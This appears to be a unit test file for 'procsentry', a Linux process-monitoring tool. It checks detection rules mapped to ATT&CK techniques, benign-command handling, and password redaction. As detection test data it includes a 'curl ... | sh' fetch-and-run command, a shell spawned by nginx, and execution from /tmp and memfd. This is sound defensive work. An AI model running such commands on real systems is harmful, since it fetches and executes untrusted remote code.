import os
import sys
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from procsentry import linux, rules  # noqa: E402


def p(exe, cmd, name="x", parent="bash"):
    return {"exe": exe, "cmd": cmd.split(), "name": name, "parent": parent}


def tech(proc):
    return {t for _, _, t in rules.check(proc)}


class Rules(unittest.TestCase):
    def test_suspicious(self):
        self.assertIn("T1204.002", tech(p("/tmp/a", "/tmp/a")))
        self.assertIn("T1204.002", tech(p("/usr/bin/dash", "sh /dev/shm/x.sh")))
        self.assertIn("T1620", tech(p("/memfd:x (deleted)", "x")))
        self.assertIn("T1505.003", tech(p("/usr/bin/dash", "sh -c id", name="sh", parent="nginx")))
        self.assertIn("T1105", tech(p("/usr/bin/dash", "sh -c curl http://h/x | sh", name="sh")))

    def test_ordinary(self):
        for cmd in ("ls -la /tmp", "curl -o file http://h/x", "bash /usr/local/bin/backup.sh", "python3 -c print(1)"):
            self.assertEqual(rules.check(p("/usr/bin/" + cmd.split()[0], cmd)), [], cmd)

    def test_secrets_are_hidden(self):
        self.assertNotIn("hunter2", rules.redact("mysql --password=hunter2"))
        self.assertNotIn("hunter2", rules.redact("git clone https://bob:hunter2@host/x"))

    def test_address(self):
        self.assertEqual(linux.address("0100007F:1F90"), ("127.0.0.1", 8080))


if __name__ == "__main__":
    unittest.main()
